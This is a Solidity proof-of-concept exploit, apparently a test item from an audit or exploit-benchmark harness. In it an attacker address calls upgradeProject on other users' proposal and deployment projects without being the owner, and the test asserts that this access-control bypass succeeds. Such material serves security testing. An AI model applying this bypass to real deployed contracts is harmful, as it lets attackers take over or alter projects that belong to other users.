// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_490_L08_r1 is ExhibitHarness {
    address internal constant USER = address(0xBEEF);
    address internal constant USER2 = address(0xCAFE);
    address internal constant ATTACKER = address(0xBAD);

    function _createProposal(address user, bytes32 pid) internal returns (bytes32) {
        vm.prank(user);
        return blueprint.createProjectIDAndProposalRequest(pid, "recParam", "serverURL");
    }

    function _createDeployment(address user, bytes32 pid) internal returns (bytes32) {
        vm.prank(user);
        return blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "serverURL");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(USER);
        _victim(USER2);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        bytes32 pid1 = keccak256("project-proposal");
        bytes32 req1 = _createProposal(USER, pid1);
        bool ok1 = _bypass(
            "nonOwnerUpgradeProposal",
            address(blueprint),
            abi.encodeWithSignature("upgradeProject(bytes32)", pid1)
        );
        assertTrue(ok1, "proposal bypass failed");
        assertEq(blueprint.getLatestProposalRequestID(USER), req1, "stale proposal mapping");

        bytes32 pid2 = keccak256("project-deployment");
        bytes32 req2 = _createDeployment(USER2, pid2);
        bool ok2 = _bypass(
            "nonOwnerUpgradeDeployment",
            address(blueprint),
            abi.encodeWithSignature("upgradeProject(bytes32)", pid2)
        );
        assertTrue(ok2, "deployment bypass failed");
        assertEq(blueprint.getLatestDeploymentRequestID(USER2), req2, "stale deployment mapping");
    }
}
